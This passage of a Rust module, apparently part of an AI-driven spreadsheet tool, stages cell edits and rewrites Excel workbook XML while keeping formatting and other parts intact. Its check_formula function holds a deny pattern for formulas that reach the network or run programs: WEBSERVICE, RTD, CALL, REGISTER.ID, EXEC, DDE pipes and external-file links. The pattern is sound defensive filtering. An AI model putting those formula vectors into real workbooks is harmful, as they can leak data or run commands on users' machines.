//! Changes cells inside an Excel workbook and makes new ones. An edit rewrites only the cells it
//! names and the stored totals that depend on them. Every other part of the file is copied as it is,
//! so formatting, charts, macros and the other sheets survive.
use crate::formulas::{self, Entry, Position, Value};
use crate::spreadsheets::{column_name, grids, number_text, read_stored, Sheet, SHEET_HEADING};
use crate::sql_sandbox::{csv_table, iso_date, plain_number};
use anyhow::{bail, Context, Result};
use quick_xml::events::{BytesStart, Event};
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, BTreeSet, HashSet};
use std::io::{Cursor, Read, Write};
use std::path::Path;
use std::sync::OnceLock;

const MAX_CHANGES: usize = 1_000;
const MAX_CELL_CHARS: usize = 32_767;
const LISTED_RESULTS: usize = 10;

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(tag = "type", content = "value", rename_all = "snake_case")]
pub enum CellInput {
    Empty,
    Number(f64),
    /// Days since 30 December 1899.
    Date(f64),
    Text(String),
    Bool(bool),
    Formula(String),
}

/// One changed cell of a staged edit. The old value lets the edit refuse to overwrite something
/// newer, and lets it be undone.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct CellChange {
    pub sheet: String,
    pub cell: String,
    pub old: CellInput,
    pub new: CellInput,
    pub old_text: String,
    pub new_text: String,
}

pub struct Edited {
    pub bytes: Vec<u8>,
    /// What the user and the model should know: new totals, and formulas left to Excel.
    pub note: String,
}

fn serial(iso: &str) -> Option<f64> {
    let mut parts = iso.split('-').map(|part| part.parse::<i64>().ok());
    let (year, month, day) = (parts.next()??, parts.next()??, parts.next()??);
    let leap = year % 4 == 0 && (year % 100 != 0 || year % 400 == 0);
    let days = match month {
        2 => 28 + i64::from(leap),
        4 | 6 | 9 | 11 => 30,
        1 | 3 | 5 | 7 | 8 | 10 | 12 => 31,
        _ => return None,
    };
    // Excel's calendar has a false 29 February 1900. Start after it.
    if !(1901..=9999).contains(&year) || !(1..=days).contains(&day) {
        return None;
    }
    let (y, m) = if month > 2 {
        (year, month - 3)
    } else {
        (year - 1, month + 9)
    };
    let before = 365 * y + y / 4 - y / 100 + y / 400 + (153 * m + 2) / 5 + day - 1;
    Some((before - 693_899) as f64)
}

fn check_formula(formula: &str) -> Result<()> {
    static NETWORK: OnceLock<Regex> = OnceLock::new();
    let network = NETWORK.get_or_init(|| {
        Regex::new(r"(?i)\b(WEBSERVICE|IMAGE|RTD|CALL|REGISTER(\.ID)?|EXEC)\s*\(").expect("pattern")
    });
    // Outside quotes: "|" starts another program (DDE), "[1]" reads another file.
    let bare: String = formula.split('"').step_by(2).collect();
    if network.is_match(&bare)
        || bare.contains('|')
        || bare.contains("[1]")
        || bare.contains(".xls")
    {
        bail!(
            "Formulas that reach other files, programs or the network are not allowed: ={formula}"
        );
    }
    if bare.contains(';') {
        bail!("Write formulas with commas and English function names, such as =SUM(B2,B5): ={formula}");
    }
    Ok(())
}

/// Understands a value as a person would type it. `decimal_comma` accepts "1 850,50".
fn parse_text(text: &str, decimal_comma: bool) -> Result<CellInput> {
    static NUMBER: OnceLock<Regex> = OnceLock::new();
    let number = NUMBER.get_or_init(|| Regex::new(r"^-?\d+(\.\d+)?$").expect("pattern"));
    let trimmed = text.trim();
    if trimmed.is_empty() {
        return Ok(CellInput::Empty);
    }
    if text.chars().count() > MAX_CELL_CHARS {
        bail!("A cell holds at most {MAX_CELL_CHARS} characters");
    }
    if let Some(formula) = trimmed
        .strip_prefix('=')
        .filter(|rest| !rest.trim().is_empty())
    {
        check_formula(formula)?;
        return Ok(CellInput::Formula(formula.trim().to_string()));
    }
    if ["TRUE", "FALSE"].contains(&trimmed) {
        return Ok(CellInput::Bool(trimmed == "TRUE"));
    }
    if let Some(day) = serial(trimmed).or_else(|| serial(&iso_date(trimmed)?)) {
        return Ok(CellInput::Date(day));
    }
    let amount = trimmed.trim_end_matches('€').trim_end();
    let plain = if number.is_match(amount) {
        Some(amount.to_string())
    } else if decimal_comma {
        plain_number(amount)
    } else {
        None
    };
    let kept_as_text = |digits: &str| {
        let whole = digits
            .trim_start_matches('-')
            .split('.')
            .next()
            .unwrap_or("");
        // "00100" is a code. Excel rounds numbers longer than 15 digits, such as references.
        (whole.len() > 1 && whole.starts_with('0'))
            || digits.bytes().filter(u8::is_ascii_digit).count() > 15
    };
    Ok(match plain {
        Some(digits) if !kept_as_text(&digits) => CellInput::Number(digits.parse()?),
        _ => CellInput::Text(text.to_string()),
    })
}

fn parse_value(value: &serde_json::Value) -> Result<CellInput> {
    static UNCLEAR: OnceLock<Regex> = OnceLock::new();
    match value {
        serde_json::Value::Null => Ok(CellInput::Empty),
        serde_json::Value::Bool(b) => Ok(CellInput::Bool(*b)),
        serde_json::Value::Number(n) => Ok(CellInput::Number(n.as_f64().context("Not a number")?)),
        serde_json::Value::String(text) => {
            let unclear =
                UNCLEAR.get_or_init(|| Regex::new(r"^-?\d{1,3},\d{3}$").expect("pattern"));
            if unclear.is_match(text.trim()) {
                bail!("{text} can mean two numbers. Write it with a dot for decimals and no thousands mark, such as 1850 or 1.85.");
            }
            parse_text(text, true)
        }
        _ => bail!("A cell value must be text, a number, a date or a formula"),
    }
}

pub(crate) fn input_text(input: &CellInput) -> String {
    match input {
        CellInput::Empty => "(empty)".into(),
        CellInput::Number(n) => number_text(*n),
        CellInput::Date(day) => {
            let date =
                calamine::ExcelDateTime::new(*day, calamine::ExcelDateTimeType::DateTime, false);
            let (year, month, day, ..) = date.to_ymd_hms_milli();
            format!("{year:04}-{month:02}-{day:02}")
        }
        CellInput::Text(text) => text.split_whitespace().collect::<Vec<_>>().join(" "),
        CellInput::Bool(b) => if *b { "TRUE" } else { "FALSE" }.into(),
        CellInput::Formula(formula) => format!("={formula}"),
    }
}

/// What a cell holds now, and how to show it.
fn current(sheet: &Sheet, (row, column): Position) -> (CellInput, String) {
    let cell = sheet
        .rows
        .iter()
        .find(|r| r.number == row + 1)
        .and_then(|r| r.cells.iter().find(|c| c.column == column));
    let Some(cell) = cell else {
        return (CellInput::Empty, input_text(&CellInput::Empty));
    };
    let input = if let Some(formula) = &cell.formula {
        CellInput::Formula(formula.clone())
    } else if let Some(number) = cell.number {
        CellInput::Number(number)
    } else if let Some(b) = cell.bool_value {
        CellInput::Bool(b)
    } else {
        CellInput::Text(cell.text.clone())
    };
    let text = match &input {
        CellInput::Number(_) => cell.text.clone(),
        other => input_text(other),
    };
    (input, text)
}

fn sheet_list(sheets: &[Sheet]) -> String {
    let names: Vec<&str> = sheets.iter().map(|s| s.name.as_str()).collect();
    names.join(", ")
}

/// Reads the `changes` a model asked for: `[{"cell": "Sheet1!B4", "value": …}]`.
pub fn parse_changes(sheets: &[Sheet], changes: &serde_json::Value) -> Result<Vec<CellChange>> {
    // Some models send the list as a string.
    let decoded;
    let changes = match changes {
        serde_json::Value::String(text) => {
            decoded = serde_json::from_str(text).context("`changes` is not a valid list")?;
            &decoded
        }
        other => other,
    };
    let list = changes
        .as_array()
        .filter(|list| !list.is_empty())
        .context("`changes` must be a list such as [{\"cell\": \"Sheet1!B4\", \"value\": 12.5}]")?;
    if list.len() > MAX_CHANGES {
        bail!("Change at most {MAX_CHANGES} cells at a time");
    }
    let mut out: Vec<CellChange> = Vec::new();
    for item in list {
        let place = item
            .get("cell")
            .and_then(|v| v.as_str())
            .context("Every change needs a `cell` such as Sheet1!B4")?;
        let value = item
            .get("value")
            .with_context(|| format!("The change of {place} has no `value`"))?;
        let (sheet, cell) = match place.rsplit_once('!') {
            Some((sheet, cell)) => {
                let name = sheet.trim_matches('\'').replace("''", "'");
                let found = sheets.iter().find(|s| s.name.eq_ignore_ascii_case(&name));
                let sheet = found.with_context(|| {
                    format!(
                        "There is no sheet {name}. The sheets are: {}",
                        sheet_list(sheets)
                    )
                })?;
                (sheet, cell)
            }
            None if sheets.len() == 1 => (&sheets[0], place),
            None => bail!(
                "Name the sheet too, such as {}!{place}. The sheets are: {}",
                sheets.first().map_or("Sheet1", |s| s.name.as_str()),
                sheet_list(sheets)
            ),
        };
        let at = formulas::parse_cell(cell.trim())
            .with_context(|| format!("{place} is not one cell, such as Sheet1!B4"))?;
        let new = parse_value(value).with_context(|| format!("Cannot use the value of {place}"))?;
        let (old, old_text) = current(sheet, at);
        out.retain(|c| c.sheet != sheet.name || formulas::parse_cell(&c.cell) != Some(at));
        out.push(CellChange {
            sheet: sheet.name.clone(),
            cell: format!("{}{}", column_name(at.1), at.0 + 1),
            old,
            new_text: input_text(&new),
            new,
            old_text,
        });
    }
    Ok(out)
}

/// Changes made on top of a draft: the later value wins, the first old value stays.
pub fn merge_changes(draft: &[CellChange], later: Vec<CellChange>) -> Vec<CellChange> {
    let mut out = draft.to_vec();
    for change in later {
        match out
            .iter_mut()
            .find(|c| c.sheet == change.sheet && c.cell == change.cell)
        {
            Some(earlier) => {
                earlier.new = change.new;
                earlier.new_text = change.new_text;
            }
            None => out.push(change),
        }
    }
    out
}

pub fn reversed(changes: &[CellChange]) -> Vec<CellChange> {
    changes
        .iter()
        .map(|c| CellChange {
            old: c.new.clone(),
            new: c.old.clone(),
            old_text: c.new_text.clone(),
            new_text: c.old_text.clone(),
            ..c.clone()
        })
        .collect()
}

pub fn diff(path: &str, changes: &[CellChange]) -> String {
    let mut out = format!("--- a/{path}\n+++ b/{path}\n");
    for c in changes {
        out.push_str(&format!(
            "- {0}!{1}: {2}\n+ {0}!{1}: {3}\n",
            c.sheet, c.cell, c.old_text, c.new_text
        ));
    }
    out
}

/// Excel and LibreOffice keep a small file next to a workbook they have open.
pub fn ensure_not_open(path: &Path) -> Result<()> {
    let name = path.file_name().unwrap_or_default().to_string_lossy();
    for lock in [format!("~${name}"), format!(".~lock.{name}#")] {
        if path.with_file_name(&lock).exists() {
            bail!("{name} is open in another program. Close it there first, or the two would overwrite each other. If it is not open, delete the leftover file {lock}.");
        }
    }
    Ok(())
}

// ---------------------------------------------------------------------------------------------
// The file's own XML

pub(crate) type Span = (usize, usize);

pub(crate) struct XmlCell {
    pub(crate) column: usize,
    pub(crate) span: Span,
    /// The start tag's attributes as written.
    pub(crate) attributes: Vec<(String, String)>,
    pub(crate) formula: Option<Span>,
    /// Other cells take their formula from this one.
    pub(crate) shared: bool,
}

pub(crate) struct XmlRow {
    pub(crate) number: usize,
    pub(crate) tag: Span,
    pub(crate) self_closed: bool,
    /// Where the closing tag starts.
    pub(crate) end: usize,
    pub(crate) cells: Vec<XmlCell>,
}

pub(crate) struct XmlSheet {
    pub(crate) prefix: String,
    pub(crate) data_tag: Span,
    pub(crate) self_closed: bool,
    pub(crate) data_end: usize,
    pub(crate) dimension: Option<Span>,
    pub(crate) merged: Vec<((usize, usize), (usize, usize))>,
    pub(crate) protected: bool,
    pub(crate) rows: Vec<XmlRow>,
}

pub(crate) fn attributes(tag: &BytesStart) -> Result<Vec<(String, String)>> {
    tag.attributes()
        .map(|attribute| {
            let attribute = attribute?;
            Ok((
                String::from_utf8(attribute.key.as_ref().to_vec())?,
                String::from_utf8(attribute.value.to_vec())?,
            ))
        })
        .collect()
}

pub(crate) fn get<'a>(attributes: &'a [(String, String)], name: &str) -> Option<&'a str> {
    attributes
        .iter()
        .find(|(key, _)| key == name)
        .map(|(_, value)| value.as_str())
}

pub(crate) fn parse_sheet(xml: &str) -> Result<XmlSheet> {
    let mut reader = quick_xml::Reader::from_str(xml);
    let mut sheet = XmlSheet {
        prefix: String::new(),
        data_tag: (0, 0),
        self_closed: false,
        data_end: 0,
        dimension: None,
        merged: Vec::new(),
        protected: false,
        rows: Vec::new(),
    };
    let (mut in_data, mut next_row, mut next_column) = (false, 0, 0);
    let mut cell: Option<XmlCell> = None;
    let mut formula_start = None;
    loop {
        let start = reader.buffer_position() as usize;
        let event = reader.read_event()?;
        let end = reader.buffer_position() as usize;
        match event {
            Event::Start(ref tag) | Event::Empty(ref tag) => {
                let empty = matches!(event, Event::Empty(_));
                match tag.local_name().as_ref() {
                    b"sheetData" => {
                        let name = String::from_utf8(tag.name().as_ref().to_vec())?;
                        sheet.prefix = name.trim_end_matches("sheetData").to_string();
                        sheet.data_tag = (start, end);
                        sheet.self_closed = empty;
                        in_data = !empty;
                    }
                    b"dimension" if empty => sheet.dimension = Some((start, end)),
                    b"sheetProtection" => {
                        sheet.protected = get(&attributes(tag)?, "sheet")
                            .is_some_and(|on| on == "1" || on == "true");
                    }
                    b"mergeCell" => {
                        sheet
                            .merged
                            .extend(get(&attributes(tag)?, "ref").and_then(formulas::parse_area));
                    }
                    b"row" if in_data => {
                        let given = get(&attributes(tag)?, "r").and_then(|r| r.parse().ok());
                        let number: usize = given.unwrap_or(next_row + 1);
                        next_row = number;
                        next_column = 0;
                        sheet.rows.push(XmlRow {
                            number,
                            tag: (start, end),
                            self_closed: empty,
                            end,
                            cells: Vec::new(),
                        });
                    }
                    b"c" if in_data => {
                        let attributes = attributes(tag)?;
                        let column = get(&attributes, "r")
                            .and_then(formulas::parse_cell)
                            .map_or(next_column, |at| at.1);
                        next_column = column + 1;
                        let found = XmlCell {
                            column,
                            span: (start, end),
                            attributes,
                            formula: None,
                            shared: false,
                        };
                        if empty {
                            sheet
                                .rows
                                .last_mut()
                                .context("A cell outside a row")?
                                .cells
                                .push(found);
                        } else {
                            cell = Some(found);
                        }
                    }
                    b"f" => {
                        if let Some(cell) = &mut cell {
                            let attributes = attributes(tag)?;
                            cell.shared = get(&attributes, "ref").is_some()
                                && get(&attributes, "t").is_some_and(|t| t != "normal");
                            if empty {
                                cell.formula = Some((start, end));
                            } else {
                                formula_start = Some(start);
                            }
                        }
                    }
                    _ => {}
                }
            }
            Event::End(ref tag) => match tag.local_name().as_ref() {
                b"f" => {
                    if let (Some(cell), Some(start)) = (&mut cell, formula_start.take()) {
                        cell.formula = Some((start, end));
                    }
                }
                b"c" => {
                    if let (Some(mut done), Some(row)) = (cell.take(), sheet.rows.last_mut()) {
                        done.span.1 = end;
                        row.cells.push(done);
                    }
                }
                b"row" if in_data => {
                    if let Some(row) = sheet.rows.last_mut() {
                        row.end = start;
                    }
                }
                b"sheetData" => {
                    sheet.data_end = start;
                    in_data = false;
                }
                _ => {}
            },
            Event::Eof => break,
            _ => {}
        }
    }
    if sheet.data_tag.1 == 0 {
        bail!("This sheet has no cells to change");
    }
    Ok(sheet)
}

pub(crate) fn escape(text: &str) -> String {
    let allowed: String = text
        .chars()
        .filter(|&c| c >= ' ' || matches!(c, '\n' | '\t'))
        .collect();
    quick_xml::escape::escape(&allowed).into_owned()
}

enum CellWrite<'a> {
    Set(&'a CellInput, Option<usize>),
    /// Keep the formula and store this result, or none when only Excel can calculate it.
    Result(Option<f64>),
}

fn cell_xml(
    prefix: &str,
    at: Position,
    content: &CellWrite,
    old: Option<&XmlCell>,
    xml: &str,
) -> String {
    let p = prefix;
    let mut tag = format!("<{p}c r=\"{}{}\"", column_name(at.1), at.0 + 1);
    let style = match content {
        CellWrite::Set(_, style) => style.map(|s| s.to_string()),
        CellWrite::Result(_) => old.and_then(|o| get(&o.attributes, "s")).map(String::from),
    };
    if let Some(style) = style {
        tag.push_str(&format!(" s=\"{style}\""));
    }
    let (kind, inner) = match content {
        CellWrite::Set(input, _) => match input {
            CellInput::Empty => return format!("{tag}/>"),
            CellInput::Number(n) => ("", format!("<{p}v>{n}</{p}v>")),
            CellInput::Date(day) => ("", format!("<{p}v>{day}</{p}v>")),
            CellInput::Bool(b) => (" t=\"b\"", format!("<{p}v>{}</{p}v>", u8::from(*b))),
            CellInput::Text(text) => (
                " t=\"inlineStr\"",
                format!(
                    "<{p}is><{p}t xml:space=\"preserve\">{}</{p}t></{p}is>",
                    escape(text)
                ),
            ),
            CellInput::Formula(formula) => ("", format!("<{p}f>{}</{p}f>", escape(formula))),
        },
        CellWrite::Result(value) => {
            let formula = old.and_then(|o| o.formula).map_or("", |(a, b)| &xml[a..b]);
            let value = value.map_or(String::new(), |v| {
                format!("<{p}v>{}</{p}v>", number_text(v))
            });
            ("", format!("{formula}{value}"))
        }
    };
    format!("{tag}{kind}>{inner}</{p}c>")
}

fn rewrite_sheet(xml: &str, sheet: &XmlSheet, writes: &BTreeMap<Position, CellWrite>) -> String {
    static SPANS: OnceLock<Regex> = OnceLock::new();
    let spans = SPANS.get_or_init(|| Regex::new(r#"\sspans="[^"]*""#).expect("pattern"));
    let p = &sheet.prefix;
    let mut by_row: BTreeMap<usize, Vec<(Position, &CellWrite)>> = BTreeMap::new();
    for (&at, write) in writes {
        by_row.entry(at.0).or_default().push((at, write));
    }
    // Pieces to swap, in the order they stand in the file.
    let mut swaps: Vec<(Span, String)> = Vec::new();
    // Both are optional hints that would be wrong once a cell is added outside them.
    swaps.extend(sheet.dimension.map(|span| (span, String::new())));
    let mut at_end = String::new();
    for (row, cells) in by_row {
        let index = sheet.rows.partition_point(|r| r.number < row + 1);
        let Some(existing) = sheet.rows.get(index).filter(|r| r.number == row + 1) else {
            let new: String = cells
                .iter()
                .map(|(at, write)| cell_xml(p, *at, write, None, xml))
                .collect();
            let new = format!("<{p}row r=\"{}\">{new}</{p}row>", row + 1);
            match sheet.rows.get(index) {
                Some(next) => swaps.push(((next.tag.0, next.tag.0), new)),
                None => at_end.push_str(&new),
            }
            continue;
        };
        let tag = spans
            .replace(&xml[existing.tag.0..existing.tag.1], "")
            .into_owned();
        if existing.self_closed {
            let new: String = cells
                .iter()
                .map(|(at, write)| cell_xml(p, *at, write, None, xml))
                .collect();
            let open = tag.trim_end_matches("/>").trim_end();
            swaps.push((existing.tag, format!("{open}>{new}</{p}row>")));
            continue;
        }
        swaps.push((existing.tag, tag));
        for (at, write) in cells {
            let old = existing.cells.iter().find(|c| c.column == at.1);
            let new = cell_xml(p, at, write, old, xml);
            let place = match old {
                Some(old) => old.span,
                None => {
                    let next = existing.cells.iter().find(|c| c.column > at.1);
                    let at = next.map_or(existing.end, |c| c.span.0);
                    (at, at)
                }
            };
            swaps.push((place, new));
        }
    }
    if sheet.self_closed {
        swaps.push((
            sheet.data_tag,
            format!("<{p}sheetData>{at_end}</{p}sheetData>"),
        ));
    } else if !at_end.is_empty() {
        swaps.push(((sheet.data_end, sheet.data_end), at_end));
    }
    swaps.sort_by_key(|(span, _)| span.0);
    let mut out = String::with_capacity(xml.len() + 1024);
    let mut done = 0;
    for ((start, end), new) in swaps {
        out.push_str(&xml[done..start]);
        out.push_str(&new);
        done = end;
    }
    out.push_str(&xml[done..]);
    out
}

/// The workbook's cell formats, as far as dates are concerned.
pub(crate) struct Styles {
    pub(crate) xml: String,
    /// Each format's place in the file and whether it shows a date.
    pub(crate) formats: Vec<(Span, bool)>,
    pub(crate) changed: bool,
}

impl Styles {
    pub(crate) fn parse(xml: String) -> Result<Self> {
        let mut reader = quick_xml::Reader::from_str(&xml);
        let mut custom: HashSet<String> = HashSet::new();
        let mut formats: Vec<(Span, bool)> = Vec::new();
        let (mut inside, mut open) = (false, None);
        loop {
            let start = reader.buffer_position() as usize;
            let event = reader.read_event()?;
            let end = reader.buffer_position() as usize;
            match event {
                Event::Start(ref tag) | Event::Empty(ref tag) => {
                    let empty = matches!(event, Event::Empty(_));
                    match tag.local_name().as_ref() {
                        b"numFmt" => {
                            let attributes = attributes(tag)?;
                            let code = get(&attributes, "formatCode").unwrap_or_default();
                            if is_date_code(code) {
                                custom.extend(get(&attributes, "numFmtId").map(String::from));
                            }
                        }
                        b"cellXfs" => inside = !empty,
                        b"xf" if inside => {
                            let attributes = attributes(tag)?;
                            let id = get(&attributes, "numFmtId").unwrap_or("0");
                            let date = custom.contains(id)
                                || id.parse().is_ok_and(|id: u32| matches!(id, 14..=17 | 22));
                            if empty {
                                formats.push(((start, end), date));
                            } else {
                                open = Some((start, date));
                            }
                        }
                        _ => {}
                    }
                }
                Event::End(ref tag) => match tag.local_name().as_ref() {
                    b"cellXfs" => inside = false,
                    b"xf" if inside => {
                        if let Some((start, date)) = open.take() {
                            formats.push(((start, end), date));
                        }
                    }
                    _ => {}
                },
                Event::Eof => break,
                _ => {}
            }
        }
        Ok(Self {
            xml,
            formats,
            changed: false,
        })
    }

    /// A format that shows a date and otherwise looks like `base`.
    fn date_format(&mut self, base: Option<usize>) -> Result<Option<usize>> {
        let base = base.unwrap_or(0);
        let Some(&((start, end), date)) = self.formats.get(base) else {
            return Ok(None);
        };
        if date {
            return Ok(Some(base));
        }
        let attribute = Regex::new(r#"\s(numFmtId|applyNumberFormat)="[^"]*""#)?;
        let xf = &self.xml[start..end];
        let name_end = xf
            .find(|c: char| c.is_whitespace() || c == '/' || c == '>')
            .context("Unreadable cell format")?;
        let tag_end = xf.find('>').context("Unreadable cell format")?;
        // Format 14 is the short date of whoever opens the file.
        let copy = format!(
            "{} numFmtId=\"14\" applyNumberFormat=\"1\"{}{}",
            &xf[..name_end],
            attribute.replace_all(&xf[name_end..tag_end], ""),
            &xf[tag_end..]
        );
        self.add_format(&copy, true).map(Some)
    }

    /// The format of a heading: like an empty cell, in bold.
    pub(crate) fn bold_format(&mut self) -> Result<Option<usize>> {
        let fonts = Regex::new(r"(?s)<((?:\w+:)?)fonts\b[^>]*>(.*?)</(?:\w+:)?fonts>")?;
        let one = Regex::new(r"(?s)<(?:\w+:)?font\s*/>|<(?:\w+:)?font\b.*?</(?:\w+:)?font>")?;
        let font_id = Regex::new(r#"\s(fontId|applyFont)="[^"]*""#)?;
        let Some(&((start, end), _)) = self.formats.first() else {
            return Ok(None);
        };
        let plain = self.xml[start..end].to_string();
        let Some(found) = fonts.captures(&self.xml) else {
            return Ok(None);
        };
        let inner = found.get(2).context("Unreadable fonts")?;
        let list: Vec<&str> = one.find_iter(inner.as_str()).map(|m| m.as_str()).collect();
        let base = Regex::new(r#"\sfontId="(\d+)""#)?
            .captures(&plain)
            .and_then(|c| c[1].parse::<usize>().ok())
            .unwrap_or(0);
        let Some(font) = list.get(base) else {
            return Ok(None);
        };
        let p = &found[1];
        let bold = if font.ends_with("/>") {
            format!("<{p}font><{p}b/></{p}font>")
        } else {
            // Bold comes first in a font.
            let old = Regex::new(r"<(?:\w+:)?b(?:\s[^>]*)?/>")?.replace_all(font, "");
            let open = old.find('>').context("Unreadable fonts")? + 1;
            format!("{}<{p}b/>{}", &old[..open], &old[open..])
        };
        let (id, at) = (list.len(), inner.end());
        let mut xml = format!("{}{bold}{}", &self.xml[..at], &self.xml[at..]);
        let count = Regex::new(r#"(<(?:\w+:)?fonts\b[^>]*?\scount=")\d+"#)?;
        xml = count
            .replace(&xml, |c: &regex::Captures| format!("{}{}", &c[1], id + 1))
            .into_owned();
        // Everything after the fonts has moved.
        *self = Self::parse(xml)?;
        let name_end = plain
            .find(|c: char| c.is_whitespace() || c == '/' || c == '>')
            .context("Unreadable cell format")?;
        let tag_end = plain.find('>').context("Unreadable cell format")?;
        let copy = format!(
            "{} fontId=\"{id}\" applyFont=\"1\"{}{}",
            &plain[..name_end],
            font_id.replace_all(&plain[name_end..tag_end], ""),
            &plain[tag_end..]
        );
        self.add_format(&copy, false).map(Some)
    }

    fn add_format(&mut self, copy: &str, date: bool) -> Result<usize> {
        let same = |((start, end), _): &(Span, bool)| &self.xml[*start..*end] == copy;
        if let Some(index) = self.formats.iter().position(same) {
            return Ok(index);
        }
        let last = self.formats.last().context("No cell formats")?.0 .1;
        self.xml.insert_str(last, copy);
        self.formats.push(((last, last + copy.len()), date));
        let count = Regex::new(r#"(<(?:\w+:)?cellXfs\b[^>]*?\scount=")\d+"#)?;
        let total = self.formats.len();
        let before = self.xml.len();
        self.xml = count
            .replace(&self.xml, |c: &regex::Captures| format!("{}{total}", &c[1]))
            .into_owned();
        // The count stands before every format, so changing its width moves them all.
        let after = self.xml.len();
        if after >= before {
            let moved = after - before;
            for (span, _) in &mut self.formats {
                *span = (span.0 + moved, span.1 + moved);
            }
        } else {
            let moved = before - after;
            for (span, _) in &mut self.formats {
                *span = (span.0.saturating_sub(moved), span.1.saturating_sub(moved));
            }
        }
        self.changed = true;
        Ok(total - 1)
    }
}

fn is_date_code(code: &str) -> bool {
    let (mut quoted, mut bracket) = (false, false);
    let mut bare = String::new();
    let mut chars = code
        .replace("&quot;", "\"")
        .chars()
        .collect::<Vec<_>>()
        .into_iter();
    while let Some(c) = chars.next() {
        match c {
            '\\' | '_' | '*' if !quoted => {
                chars.next();
            }
            '"' => quoted = !quoted,
            '[' if !quoted => bracket = true,
            ']' => bracket = false,
            _ if !quoted && !bracket => bare.push(c.to_ascii_lowercase()),
            _ => {}
        }
    }
    !bare.contains("general") && bare.contains('d') || bare.contains("yy")
}

pub(crate) struct Package {
    pub(crate) parts: BTreeMap<String, String>,
    pub(crate) workbook: String,
    pub(crate) links: String,
    /// Sheet name and the part that holds it.
    pub(crate) sheets: Vec<(String, String)>,
    pub(crate) styles: Option<String>,
    pub(crate) base_1904: bool,
    pub(crate) changed: HashSet<String>,
}

pub(crate) fn part(archive: &mut zip::ZipArchive<Cursor<&[u8]>>, name: &str) -> Result<String> {
    let mut text = String::new();
    archive
        .by_name(name)
        .with_context(|| format!("The workbook has no {name}"))?
        .read_to_string(&mut text)
        .with_context(|| format!("{name} is not readable text"))?;
    // quick-xml strips a leading UTF-8 BOM without shifting buffer_position().
    if text.starts_with('\u{feff}') {
        text.remove(0);
    }
    Ok(text)
}

/// Id, type and target of each relationship.
pub(crate) fn relationships(xml: &str, folder: &str) -> Result<Vec<(String, String, String)>> {
    let mut reader = quick_xml::Reader::from_str(xml);
    let mut out = Vec::new();
    loop {
        match reader.read_event()? {
            Event::Start(tag) | Event::Empty(tag)
                if tag.local_name().as_ref() == b"Relationship" =>
            {
                let attributes = attributes(&tag)?;
                let value = |name| get(&attributes, name).unwrap_or_default().to_string();
                let target = value("Target");
                let path = match target.strip_prefix('/') {
                    Some(absolute) => absolute.to_string(),
                    None => format!("{folder}{}", target.trim_start_matches("./")),
                };
                out.push((value("Id"), value("Type"), path));
            }
            Event::Eof => return Ok(out),
            _ => {}
        }
    }
}

impl Package {
    pub(crate) fn open(archive: &mut zip::ZipArchive<Cursor<&[u8]>>) -> Result<Self> {
        let workbook = relationships(&part(archive, "_rels/.rels")?, "")?
            .into_iter()
            .find(|(_, kind, _)| kind.ends_with("/officeDocument"))
            .map_or("xl/workbook.xml".to_string(), |(_, _, path)| path);
        let (folder, file) = workbook.rsplit_once('/').unwrap_or(("", &workbook));
        let folder = if folder.is_empty() {
            String::new()
        } else {
            format!("{folder}/")
        };
        let links = format!("{folder}_rels/{file}.rels");
        let links_xml = part(archive, &links)?;
        let related = relationships(&links_xml, &folder)?;
        let xml = part(archive, &workbook)?;
        let mut reader = quick_xml::Reader::from_str(&xml);
        let (mut sheets, mut base_1904) = (Vec::new(), false);
        loop {
            match reader.read_event()? {
                Event::Start(tag) | Event::Empty(tag) => match tag.local_name().as_ref() {
                    b"sheet" => {
                        let attributes = attributes(&tag)?;
                        let name = quick_xml::escape::unescape(
                            get(&attributes, "name").unwrap_or_default(),
                        )?
                        .into_owned();
                        let id = attributes
                            .iter()
                            .find(|(key, _)| key.ends_with(":id"))
                            .map(|(_, id)| id.as_str());
                        let target = related.iter().find(|(rel, _, _)| Some(rel.as_str()) == id);
                        sheets.extend(target.map(|(_, _, path)| (name, path.clone())));
                    }
                    b"workbookPr" => {
                        base_1904 = get(&attributes(&tag)?, "date1904")
                            .is_some_and(|on| on == "1" || on == "true");
                    }
                    _ => {}
                },
                Event::Eof => break,
                _ => {}
            }
        }
        let styles = related
            .iter()
            .find(|(_, kind, _)| kind.ends_with("/styles"))
            .map(|(_, _, path)| path.clone());
        Ok(Self {
            parts: BTreeMap::from([(workbook.clone(), xml), (links.clone(), links_xml)]),
            workbook,
            links,
            sheets,
            styles,
            base_1904,
            changed: HashSet::new(),
        })
    }

    pub(crate) fn set(&mut self, name: &str, xml: String) {
        self.parts.insert(name.to_string(), xml);
        self.changed.insert(name.to_string());
    }

    /// Asks Excel to calculate everything when it opens the file, and drops its list of formula
    /// cells, which would be wrong and which Excel makes again by itself.
    pub(crate) fn ask_for_calculation(
        &mut self,
        archive: &mut zip::ZipArchive<Cursor<&[u8]>>,
    ) -> Result<Vec<String>> {
        let xml = self.parts[&self.workbook].clone();
        let existing = Regex::new(r"<(\w+:)?calcPr\b[^>]*?(/?)>")?;
        let old_flag = Regex::new(r#"\sfullCalcOnLoad="[^"]*""#)?;
        let xml = if let Some(found) = existing.find(&xml) {
            let tag = old_flag.replace(found.as_str(), "").into_owned();
            let close = if tag.ends_with("/>") { "/>" } else { ">" };
            let open = tag.trim_end_matches(close).trim_end().to_string();
            format!(
                "{}{open} fullCalcOnLoad=\"1\"{close}{}",
                &xml[..found.start()],
                &xml[found.end()..]
            )
        } else {
            let before =
                Regex::new(r"</(\w+:)?(definedNames|externalReferences|functionGroups|sheets)>")?;
            let last = before
                .captures_iter(&xml)
                .last()
                .context("Unreadable workbook")?;
            let prefix = last.get(1).map_or("", |m| m.as_str());
            let end = last.get(0).map_or(0, |m| m.end());
            format!(
                "{}<{prefix}calcPr fullCalcOnLoad=\"1\"/>{}",
                &xml[..end],
                &xml[end..]
            )
        };
        let name = self.workbook.clone();
        self.set(&name, xml);

        let links = self.links.clone();
        let folder = name
            .rsplit_once('/')
            .map_or(String::new(), |(f, _)| format!("{f}/"));
        let chain: Vec<String> = relationships(&self.parts[&links], &folder)?
            .into_iter()
            .filter(|(_, kind, _)| kind.ends_with("/calcChain"))
            .map(|(_, _, path)| path)
            .collect();
        if !chain.is_empty() {
            let link = Regex::new(
                r#"(?s)<(\w+:)?Relationship\b[^>]*/calcChain"[^>]*(?:/>|>.*?</(\w+:)?Relationship>)"#,
            )?;
            let cleaned = link.replace_all(&self.parts[&links], "").into_owned();
            self.set(&links, cleaned);
            let kinds = part(archive, "[Content_Types].xml")?;
